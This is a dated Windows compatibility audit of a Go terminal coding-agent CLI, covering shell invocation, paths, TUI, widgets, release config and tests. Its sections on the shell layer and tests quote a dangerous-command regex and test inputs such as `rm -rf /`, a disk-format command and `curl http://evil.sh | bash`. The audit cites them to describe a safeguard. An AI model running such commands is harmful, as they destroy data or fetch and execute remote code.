# Windows Compatibility Audit — LlamaTerm (`lt`)

**Date:** Sun Dec 20 2026
**Branch:** main
**Go version:** 1.25.0 (`go.mod:3`)
**Build model:** Pure Go, `CGO_ENABLED=0` (`.goreleaser.yml:15`)

---

> **This is a record of the code on 2026-12-20, before v2.0.0.** It is not kept up to date, and its line numbers no longer match.
> As of v2.1.0: shell execution (section 1) and the default shell (section 6) are fixed, and releases include Windows zips for amd64 and arm64.
> Still open: there is no PowerShell widget (section 4; `lt widget` has bash, zsh and fish only), `install.sh` is Unix-only, and the winget package is submitted but not yet published (section 5).

## Overview

This audit examines seven areas of Windows compatibility for the LlamaTerm
terminal coding-agent project. Every finding below cites `file:line` evidence
from the source tree.

**Key structural finding:** The codebase was written exclusively for Unix-like
systems (macOS/Linux). The *only* Windows-specific code path in the entire
repository is the clipboard support in `internal/cli/clipboard.go`
(`cmd /c clip`). Shell execution, the shell widget, the install scripts, and
the default config all assume Unix shells and paths. Go compilation and
cross-platform path handling (via `filepath`) are correct, but the runtime
shell layer is not portable.

---

## 1. Shell Execution

**Status: BROKEN — shell execution fails on Windows by default**

The entire shell-execution layer assumes a POSIX shell (`/bin/sh`, `/bin/zsh`).

### Evidence

| File | Line | Finding |
|------|------|---------|
| `internal/shellrun/shellrun.go` | 45–53 | `ResolveShell()` returns the configured shell, else `$SHELL` env var, else hardcodes `/bin/sh`. No `runtime.GOOS` branch — Windows has no `$SHELL` and `/bin/sh` does not exist. |
| `internal/shellrun/shellrun.go` | 49 | Reads `os.Getenv("SHELL")` — a Unix-only environment variable. Windows sets `COMSPEC` (pointing to `cmd.exe`) instead. |
| `internal/shellrun/shellrun.go` | 52 | Fallback `return "/bin/sh"` — a Unix-only path literal. |
| `internal/shellrun/shellrun.go` | 58 | `exec.Command(ResolveShell(shell), "-c", command)` — the `-c` flag is POSIX-shell syntax (`sh -c`, `zsh -c`). `cmd.exe` uses `/c` (slash, not dash), and PowerShell uses `-Command` (different semantics). |
| `internal/shellrun/shellrun.go` | 77 | Same `exec.CommandContext(ctx, ResolveShell(shell), "-c", command)` pattern in `RunCapture`. |
| `internal/config/config.go` | 43 | Default `Shell: "/bin/zsh"` — a Unix-only path. On Windows this binary does not exist. |
| `config.example.yaml` | 11 | `shell: /bin/zsh` — propagated to users via example config. |
| `internal/cli/config.go` | 104 | `lt config init` writes a config file with `shell: /bin/zsh` baked in — every new Windows user gets a broken default. |
| `internal/cli/cmd.go` | 151 | `executeCommand` passes `cfg.Shell` to `shellrun.RunInteractive` — inherits the `/bin/sh` problem. |
| `internal/tools/builtin_exec.go` | 41 | `run_command` tool calls `shellrun.RunCapture(ctx, a.Command, t.ws.Shell)` — same Unix-only path. |
| `internal/cli/commands_test.go` | 440–441 | `t.Skip("Skipping shell test on Windows")` — the test suite itself acknowledges shell tests cannot pass on Windows. |
| `internal/cli/commands_test.go` | 1571–1572 | Second skip at `TestExecuteCommandVariations`. |
| `internal/cli/commands_test.go` | 444, 1575 | Tests hardcode `cfg.Shell = "/bin/sh"`. |
| `internal/agent/agent_test.go` | 46 | Test workspace `Shell: "/bin/sh"`. |
| `internal/tools/tools_test.go` | 14 | Test workspace `Shell: "/bin/sh"`. |
| `internal/cli/chat_agent_tui_test.go` | 124 | Test workspace `Shell: "/bin/sh"`. |
| `internal/cli/complete.go` | 45, 50 | System prompt tells the LLM: "Prefer common, portable POSIX/Unix tooling" — the completion engine is explicitly told to generate Unix commands, which won't run in `cmd.exe` or PowerShell. |

### Summary

The shell layer has zero Windows awareness. `ResolveShell` is the single point
through which all shell execution flows (`cmd`, `run_command` tool, and
`lt complete`'s backend), and it unconditionally produces a Unix path and a
Unix `-c` invocation. On Windows, `cmd /c lt cmd "ls -la"` will fail because
`/bin/sh` does not exist and the `-c` flag is not understood by `cmd.exe`.

### What's needed

Implement `ResolveShell` with `runtime.GOOS == "windows"` branching: detect
whether to use `cmd.exe /c`, `powershell -Command`, or `winget`-style shells.
The `-c` vs `/c` vs `-Command` invocation must also adapt. The
`IsDangerous` regex patterns (e.g. `curl.*\|\s*bash` at `shellrun.go:29`)
should recognize Windows equivalents. Default `Shell` config should default
to a sensible Windows shell.

**Effort: L**

---

## 2. Path Handling

**Status: GOOD — uses `filepath` package correctly throughout**

All path construction in the codebase uses Go's `filepath` package, which
automatically uses `\` separators on Windows and `/` on Unix.

### Evidence

| File | Line | Finding |
|------|------|---------|
| `internal/tools/builtin.go` | 30–42 | `resolve()` uses `filepath.IsAbs`, `filepath.Join`, `filepath.Clean`, `filepath.Rel` — correct cross-platform logic. |
| `internal/tools/builtin.go` | 37 | Uses `string(filepath.Separator)` in the `..` boundary check — adapts to OS. |
| `internal/cli/conversations.go` | 37–45 | `getConversationsDir()` uses `filepath.Join(configDir, "lt", "conversations")` — cross-platform. |
| `internal/cli/history.go` | 128–136 | `getHistoryPath()` uses `filepath.Join` for all three path branches. |
| `internal/cli/agent.go` | 145–149 | `auditLogPath()` uses `filepath.Join` for both `UserConfigDir` and fallback. |
| `internal/cli/rag.go` | 24–32 | `ragDir()` uses `filepath.Join` for all branches. |
| `internal/cli/rag.go` | 39 | `ragStorePath()` uses `filepath.Join`. |
| `internal/cli/config.go` | 79, 82 | `filepath.Dir(path)` for config directory creation. |
| `internal/config/config.go` | 59–67 | Config file search paths all use `filepath.Join`. |
| `internal/config/config.go` | 111–118 | `GetConfigPath()` uses `filepath.Join`. |
| `internal/cli/conversations.go` | 72–81 | `sanitizeFilename()` strips `/`, `\`, `:`, `*`, `?`, `"`, `<`, `>`, `|` — this set covers both Unix (`/`) and Windows (`:`, `*`, `?`, etc.) invalid filename characters. |

### Summary

No hardcoded `/` separators in path construction. The `filepath` package is
used consistently. File-system boundary checks in `resolve()` adapt to the OS.

**Effort: S** (none needed)

---

## 3. TTY / Terminal

**Status: WORKS — TTY detection and TUI rendering are cross-platform**

The project uses `os.ModeCharDevice` for TTY detection (which works on Windows)
and Bubble Tea / Lipgloss / Glamour for TUI rendering (all of which support
Windows terminals).

### Evidence

| File | Line | Finding |
|------|------|---------|
| `internal/cli/chat.go` | 95–98 | `isTerminal()` checks `os.ModeCharDevice` — works on Windows (conhost, Windows Terminal, etc.). |
| `internal/cli/chat.go` | 55, 73 | TUI routing: `if stdinForChat == nil && isTerminal()` — uses the portable check above. |
| `internal/cli/markdown.go` | 15 | `os.Stdout.Stat()` + `os.ModeCharDevice` — portable TTY detection for markdown rendering. |
| `internal/cli/markdown.go` | 42 | Same pattern in `isTerminalOutput()`. |
| `internal/cli/chat_tui.go` | 722–726 | `tea.NewProgram(model, tea.WithAltScreen(), tea.WithMouseCellMotion())` — Bubble Tea supports Windows terminals including Windows Terminal, ConEmu, and wt.exe. |
| `internal/cli/chat_agent_tui.go` | 297–332 | Agentic TUI also uses `tea.NewProgram` — same cross-platform support. |
| `internal/cli/chat_tui.go` | 20–24 | `lipgloss.Color("#7C3AED")` etc. — Lipgloss normalizes ANSI colors to the platform's capabilities (Windows Console API on older systems, true-color on modern). |
| `internal/cli/chat_tui.go` | 1, 118 | Unicode box-drawing characters (`╭─╮╰│`) — render correctly in Windows Terminal and PowerShell with UTF-8 code page (65001). |
| `internal/cli/chat.go` | 118–121 | Unicode UI border in the simple chat mode — same as above. |

### Minor concern: raw ANSI escape codes

| File | Line | Finding |
|------|------|---------|
| `internal/cli/root.go` | 157–172 | `printError`, `printSuccess`, `printWarning`, `printInfo` use raw `\033[91m` / `\033[92m` etc. escape sequences. These render in modern Windows terminals (Windows Terminal, PSReadLine) but not in legacy `cmd.exe` without ANSI enabled. Not a blocker — the bytes are always emitted; rendering depends on the terminal. |
| `internal/cli/chat_agent.go` | 144 | Plain REPL printer uses `\033[96m` for tool activity lines — same as above. |

### Summary

TTY detection is portable. The Bubble Tea TUI stack (Bubble Tea, Lipgloss,
Glamour, Bubbles) all officially support Windows. Raw ANSI escapes in
helper functions work in any modern Windows terminal. This is the *best*
area of the codebase for Windows compatibility.

**Effort: S** (none needed; ANSI codes are a cosmetic consideration only)

---

## 4. Widgets

**Status: BROKEN — shell widgets only support bash/zsh/fish; no PowerShell support**

The shell widget system (`lt widget`) generates integration scripts for Unix
shells only. The scripts themselves use Unix-only redirection syntax.

### Evidence

| File | Line | Finding |
|------|------|---------|
| `internal/cli/complete.go` | 79 | `widgetCmd` — "Print a shell keybinding..." |
| `internal/cli/complete.go` | 95 | `ValidArgs: []string{"bash", "zsh", "fish"}` — only three Unix shells accepted. |
| `internal/cli/complete.go` | 104 | Returns error: "unsupported shell %q (use bash, zsh, or fish)". |
| `internal/cli/complete.go` | 120 | zsh widget script: `out="$(lt complete -- "$buf" 2>/dev/null)"` — `2>/dev/null` is Unix-only stderr redirection. |
| `internal/cli/complete.go` | 136 | bash widget script: same `2>/dev/null` pattern. |
| `internal/cli/complete.go` | 149 | fish widget script: same `2>/dev/null` pattern. |
| `install.sh` | 1 | `#!/bin/bash` — bash-only installer. |
| `install.sh` | 28–29 | Uses `uname -s` and `uname -m` for OS/arch detection — Unix-only (not available on native Windows; only in WSL/Git Bash). |
| `README.md` | — | No mention of Windows or PowerShell anywhere in the README. |

### Summary

There is no PowerShell or Windows shell integration. The widget system and
the completion backend are tied to POSIX shell semantics. Windows users
cannot use the Ctrl-G widget feature, and the installation script
(`install.sh`) cannot run natively on Windows.

Note: the `lt complete` command itself (the backend) doesn't depend on the
shell — it just calls an API — but the *widget wrapper* that calls it is
Unix-only, and the generated commands are Unix-oriented.

### What's needed

Add `powershell` as a `ValidArgs` option in `widgetCmd` and generate a
PowerShell script using `$null = lt complete -- $buf 2>$null` syntax.
Consider a Windows-specific installer (PowerShell script or `winget` package).
Document native Windows usage and prerequisites (e.g., Windows Terminal).

**Effort: M**

---

## 5. Build / Release

**Status: WORKS (cross-compilation) — but install mechanisms are Unix-only**

### Evidence

| File | Line | Finding |
|------|------|---------|
| `.goreleaser.yml` | 7–13 | Builds from `./cmd/lt`, binary name `lt`, `CGO_ENABLED=0`. |
| `.goreleaser.yml` | 16–22 | `goos: [linux, darwin, windows]` × `goarch: [amd64, arm64]` — cross-compilation for Windows is configured. |
| `.goreleaser.yml` | 23 | `ldflags: -s -w` — standard, cross-platform. |
| `.goreleaser.yml` | 25 | ldflag path uses `github.com/adammpkins/llamaterm/internal/cli.Version` — note: module path is `llama-terminal-completion` (per `go.mod:1`), but this says `llamaterm` — **potential build bug** for the version string, though it won't break compilation. |
| `.goreleaser.yml` | 31–33 | `format_overrides: goos: windows → format: zip` — correct Windows archive format. |
| `Makefile` | 22–25 | `build` target: `go build -ldflags ... -o bin/lt ./cmd/lt` — works on Windows with `go build` but `mkdir -p` and the binary extension are implicit. |
| `Makefile` | 28–39 | `install` target: uses shell `cp`, `mkdir -p`, `which`, `$HOME/go/bin` — Unix-only. Won't work with `make` on Windows without WSL/Git Bash. |
| `Makefile` | 42–44 | `install-local`: `sudo cp ... /usr/local/bin/` — Unix-only. |
| `go.mod` | 3 | `go 1.25.0` — modern Go with full Windows support. |
| `go.mod` | 18 | `atotto/clipboard` (indirect) — a clipboard library that supports Windows; though `clipboard.go` implements its own Windows path (`cmd /c clip`), this dep is available if needed. |

### Summary

The Go code compiles cleanly for Windows (`GOOS=windows`). GoReleaser is
configured to produce `.zip` archives for Windows. However, the `Makefile`
targets (`install`, `install-local`) and the `install.sh` script are
Unix-only. Windows users must either build from source (`go build`) or
rely solely on GoReleaser-produced binaries (no documented install path).

The `llamaterm` path mismatch in `.goreleaser.yml:25` (`.goreleaser.yml:25`
writes `github.com/adammpkins/llamaterm/...`) versus the actual module path
`github.com/adammpkins/llama-terminal-completion` (go.mod:1) means the
`Version` ldflags injection fails silently — the binary will compile but
`lt version` will show the default/empty string. This affects all platforms,
not just Windows.

### What's needed

Fix the module path in `.goreleaser.yml:25` to `github.com/adammpkins/llama-terminal-completion`.
Document a Windows install path (download GoReleaser zip → add to PATH, or
`winget` package). The Makefile is secondary (Windows users typically use
`go build` or the release binary directly).

**Effort: S** (the build itself works; only install scripting and docs need fixing)

---

## 6. Config

**Status: PARTIALLY WORKS — config paths are cross-platform, but default shell is Unix-only**

### Evidence

| File | Line | Finding |
|------|------|---------|
| `internal/config/config.go` | 59 | Uses `os.UserConfigDir()` — on Windows returns `%APPDATA%` (e.g., `C:\Users\user\AppData\Roaming`). Cross-platform. |
| `internal/config/config.go` | 60 | `filepath.Join(configDir, "lt")` — cross-platform path. |
| `internal/config/config.go` | 111–118 | `GetConfigPath()` uses `os.UserConfigDir()` → `filepath.Join(configDir, "lt", "config.yaml")` — correct on Windows. |
| `internal/config/config.go` | 43 | `DefaultConfig()` sets `Shell: "/bin/zsh"` — **Unix-only default**. On Windows this binary doesn't exist. |
| `internal/config/config.go` | 50 | `viper.AutomaticEnv()` — works cross-platform. |
| `internal/config/config.go` | 70–87 | All env var bindings (`LT_*`, `OPENAI_*`) — cross-platform. |
| `config.example.yaml` | 11 | `shell: /bin/zsh` — example config ships with a Unix-only default. |
| `internal/cli/config.go` | 104 | `lt config init` writes `shell: /bin/zsh` into the generated config — every new user gets a broken default on Windows. |
| `internal/cli/config.go` | 129 | `os.WriteFile(path, ...)` — writes config file. Path comes from `config.GetConfigPath()` — cross-platform. |
| `internal/cli/config.go` | 80 | `os.MkdirAll(dir, 0755)` — permissions are ignored on Windows but the call succeeds. |

### Summary

Config file *location* and *loading* are fully cross-platform (`/AppData/Roaming/lt/config.yaml`
on Windows). Environment variable overrides work. The only problem is the
**default `Shell` value** (`/bin/zsh`), which is meaningless on Windows and
will cause immediate failures when any shell-execution feature is used. The
`lt config init` command propagates this bad default.

### What's needed

Make the default `Shell` value platform-aware:

```go
func defaultShell() string {
    if runtime.GOOS == "windows" {
        return "cmd.exe"
    }
    return "/bin/zsh"
}
```

Update `DefaultConfig()` (`config.go:43`) and `lt config init` (`config.go:104`) to use it.

**Effort: S**

---

## 7. Tests

**Status: PARTIALLY WINDOWS-AWARE — tests explicitly skip shell tests on Windows, but many hardcode Unix paths**

### Evidence

| File | Line | Finding |
|------|------|---------|
| `internal/cli/commands_test.go` | 440–441 | `if runtime.GOOS == "windows" { t.Skip("Skipping shell test on Windows") }` — **TestExecuteCommand** is aware of Windows. |
| `internal/cli/commands_test.go` | 1571–1572 | **TestExecuteCommandVariations** — same skip. |
| `internal/cli/clipboard_test.go` | 100–113 | `TestGetClipboardCommandWindows` — has explicit Windows test case for `cmd /c clip`. |
| `internal/cli/clipboard_test.go` | 9–26 | `TestGetClipboardCommandDarwin` — macOS test. |
| `internal/cli/clipboard_test.go` | 28–42 | `TestGetClipboardCommandLinuxXclip` — Linux test. |
| `internal/shellrun/shellrun_test.go` | 34–35 | `TestResolveShell` expects `ResolveShell("/bin/zsh")` == `"/bin/zsh"` — Unix path. |
| `internal/shellrun/shellrun_test.go` | 38–39 | `TestResolveShell` expects `ResolveShell("")` == `"/bin/sh"` — hardcodes the Unix fallback. This test will fail on Windows if `ResolveShell` is made platform-aware (unless also made platform-aware in tests). |
| `internal/cli/commands_test.go` | 444, 1575 | `cfg.Shell = "/bin/sh"` — tests hardcode the Unix shell. |
| `internal/agent/agent_test.go` | 46 | `Shell: "/bin/sh"` in test workspace. |
| `internal/tools/tools_test.go` | 14 | `Shell: "/bin/sh"` in test workspace. |
| `internal/cli/chat_agent_tui_test.go` | 124 | `Shell: "/bin/sh"` in test workspace. |
| `internal/shellrun/shellrun_test.go` | 16–21 | `TestIsDangerous` uses commands like `rm -rf /`, `mkfs.ext4 /dev/sda1`, `curl http://evil.sh \| bash` — Unix-specific commands. These are fine as pattern-matching tests (they don't actually execute), but the patterns themselves are Unix-centric. |
| `internal/cli/history_test.go` | 108–109 | Sets `os.Setenv("HOME", tmpDir)` — uses `$HOME` which is typically unset or points to a different location on Windows. The fallback in `getHistoryPath()` uses `os.UserHomeDir()` which is correct, but this test bypasses it. |
| `internal/cli/history_test.go` | 210 | Compares against `filepath.Join("/mock/home", ".lt_history.json")` — hardcodes a Unix path. |

### Summary

The test suite shows *awareness* of Windows (two explicit `t.Skip` calls and
a dedicated clipboard Windows test), but the awareness is minimal. Shell
tests are skipped outright rather than adapted. Many test fixtures hardcode
`/bin/sh` and `/bin/zsh` paths. The `TestResolveShell` test explicitly
asserts `/bin/sh` as the fallback, which would need to change if
`ResolveShell` becomes platform-aware.

### What's needed

1. Make shell-related test skips more granular — skip only for tests that
   actually *invoke* a shell, not for pattern-matching tests (`IsDangerous`).
2. Make `TestResolveShell` platform-aware: expect `"cmd.exe"` or `"powershell"`
   on Windows.
3. Use `t.TempDir()` (already done in some tests) instead of `$HOME` overrides.
4. Consider running CI on Windows (`go test` with `GOOS=windows` cross-testing,
   or a Windows runner in GitHub Actions. Correction: `.github/workflows/ci.yml` DOES exist and already includes a `windows-latest` cell, but its Go matrix (1.21/1.22) predates `go.mod`'s `go 1.25.0`, and the Windows cell fails on the `/bin/sh` fixtures above.

**Effort: M**

---

## Verdict Table

| Capability | Works on Windows today? | What's needed | Effort |
|---|---|---|---|
| **Shell execution** (`lt cmd`, `run_command` tool, `lt complete`) | ❌ No | Add `runtime.GOOS` branching in `ResolveShell()`; handle `-c` vs `/c` vs `-Command`; make `IsDangerous` patterns Windows-aware | **L** |
| **Path handling** (workspace boundary, config paths, RAG, history, sessions) | ✅ Yes | None — already uses `filepath` package correctly | **S** |
| **TTY / terminal detection + TUI** (chat TUI, agentic TUI, markdown rendering) | ✅ Yes | None — uses `os.ModeCharDevice` + Bubble Tea stack with Windows support; raw ANSI codes work in modern terminals | **S** |
| **Shell widgets** (`lt widget bash\|zsh\|fish`) | ❌ No | Add `powershell` widget generation; replace `2>/dev/null` with Windows equivalents | **M** |
| **Build / release** (GoReleaser cross-compilation) | ✅ Yes (builds) / ❌ No (install) | Fix module path in `.goreleaser.yml:25` (`llamaterm` → `llama-terminal-completion`); provide Windows install docs (zip download or `winget`) | **S** |
| **Config** (file location, env vars, loading) | ✅ Yes (location) / ❌ No (default shell) | Make default `Shell` platform-aware (`cmd.exe` on Windows); update `lt config init` template | **S** |
| **Tests** | ❌ Partial | Make shell tests platform-aware (not just skipped); make `TestResolveShell` expect Windows fallback; replace `$HOME` overrides with `t.TempDir()`; add Windows CI | **M** |

---

## Summary Recommendation

The project compiles and runs on Windows for **non-shell** features (API
calls, file operations, TUI rendering). However, the defining feature of a
"terminal coding agent" — shell execution — is completely broken on Windows.

**Top priorities for Windows support:**

1. **Shell execution layer** (`internal/shellrun/shellrun.go`) — the single
   biggest blocker. Needs `runtime.GOOS` branching and Windows shell
   invocation support. Effort: **L**.

2. **Default config shell** (`internal/config/config.go:43`, `internal/cli/config.go:104`)
   — quick fix but critical, since it breaks the first-time user experience.
   Effort: **S**.

3. **Shell widgets** (`internal/cli/complete.go`) — user-facing feature gap.
   Effort: **M**.

4. **Build path fix** (`.goreleaser.yml:25` — `llamaterm` →
   `llama-terminal-completion`) — affects all platforms; quick fix. Effort:
   **S**.

5. **Tests** — make Windows-aware tests pass instead of skipping. Effort: **M**.

Notably, the codebase's use of `filepath`, `os.UserConfigDir()`,
`os.ModeCharDevice`, and the Bubble Tea ecosystem means that the **non-shell
infrastructure is already Windows-ready**. The work is concentrated in the
shell-execution and shell-integration layers, which are Unix-assumption-heavy
by design.
